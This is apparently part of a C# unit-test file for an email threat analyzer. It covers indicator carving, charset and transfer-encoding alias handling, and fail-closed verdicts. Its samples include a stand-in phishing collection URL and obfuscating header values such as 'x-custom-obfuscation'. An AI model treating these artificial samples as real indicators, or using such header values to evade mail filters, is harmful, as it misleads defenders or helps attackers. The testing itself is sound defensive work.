        Assert.DoesNotContain(Read(Message("Hello", "text/plain").Replace("Garden", "Garden <bo@fabrikam.example>", StringComparison.Ordinal)).CarvedIocs, i => i.Value.Contains("fabrikam", StringComparison.Ordinal));
        Assert.Contains(Read(Message("Please open <https://collect.sign-\r\nin.example.net/p>.", "text/plain")).CarvedIocs, i => i.Value == "https://collect.sign-in.example.net/p");
    }

    [Theory]
    [InlineData("cp932")]
    [InlineData("ms932")]
    [InlineData("cp936")]
    [InlineData("cp949")]
    [InlineData("cp950")]
    [InlineData("big-5")]
    [InlineData("euc_jp")]
    [InlineData("euc_kr")]
    [InlineData("macroman")]
    [InlineData("windows1252")]
    [InlineData("win1252")]
    [InlineData("iso8859-15")]
    [InlineData("iso_8859-1")]
    [InlineData("latin-9")]
    [InlineData("latin9")]
    [InlineData("latin2")]
    [InlineData("latin3")]
    [InlineData("latin4")]
    [InlineData("latin5")]
    [InlineData("latin7")]
    public void RealWorldInternationalCharsetAliases_AreRecognizedAsBenign(string charset)
    {
        var eml = $"From: billing@vendor.example\r\nTo: accounts@contoso.example\r\nSubject: Monthly invoice\r\nMIME-Version: 1.0\r\nContent-Type: text/plain; charset=\"{charset}\"\r\nContent-Transfer-Encoding: 7bit\r\n\r\nInvoice 12345 attached.\r\n";
        var result = Read(eml);
        Assert.Equal(ThreatVerdict.Benign, result.Verdict);
        Assert.DoesNotContain(result.Findings, AnalysisGap.IsIn);
    }

    [Theory]
    [InlineData("7-bit")]
    [InlineData("8-bit")]
    [InlineData("none")]
    [InlineData("7bit; charset=utf-8")]
    public void RealWorldIdentityTransferEncodingVariants_AreRecognizedAsBenign(string cte)
    {
        var eml = $"From: news@vendor.example\r\nTo: ana@contoso.example\r\nSubject: Weekly digest\r\nMIME-Version: 1.0\r\nContent-Type: text/plain; charset=utf-8\r\nContent-Transfer-Encoding: {cte}\r\n\r\nWeekly digest body.\r\n";
        var result = Read(eml);
        Assert.Equal(ThreatVerdict.Benign, result.Verdict);
        Assert.DoesNotContain(result.Findings, AnalysisGap.IsIn);
    }

    [Theory]
    [InlineData("x-totally-bogus-999", "7bit")]
    [InlineData("unknown-8bit", "7bit")]
    [InlineData("utf-8", "x-custom-obfuscation")]
    [InlineData("utf-8", "; base64")]
    [InlineData("utf-8", "; x-custom-obfuscation")]
    public void UnrecognizedCharsetOrTransferEncoding_StillFailsClosedAsUnknown(string charset, string cte)
    {
        var eml = $"From: unknown@vendor.example\r\nTo: ana@contoso.example\r\nSubject: Notice\r\nMIME-Version: 1.0\r\nContent-Type: text/plain; charset=\"{charset}\"\r\nContent-Transfer-Encoding: {cte}\r\n\r\nHello.\r\n";
        var result = Read(eml);
        Assert.Equal(ThreatVerdict.Unknown, result.Verdict);
        Assert.Contains(result.Findings, AnalysisGap.IsIn);
    }
}
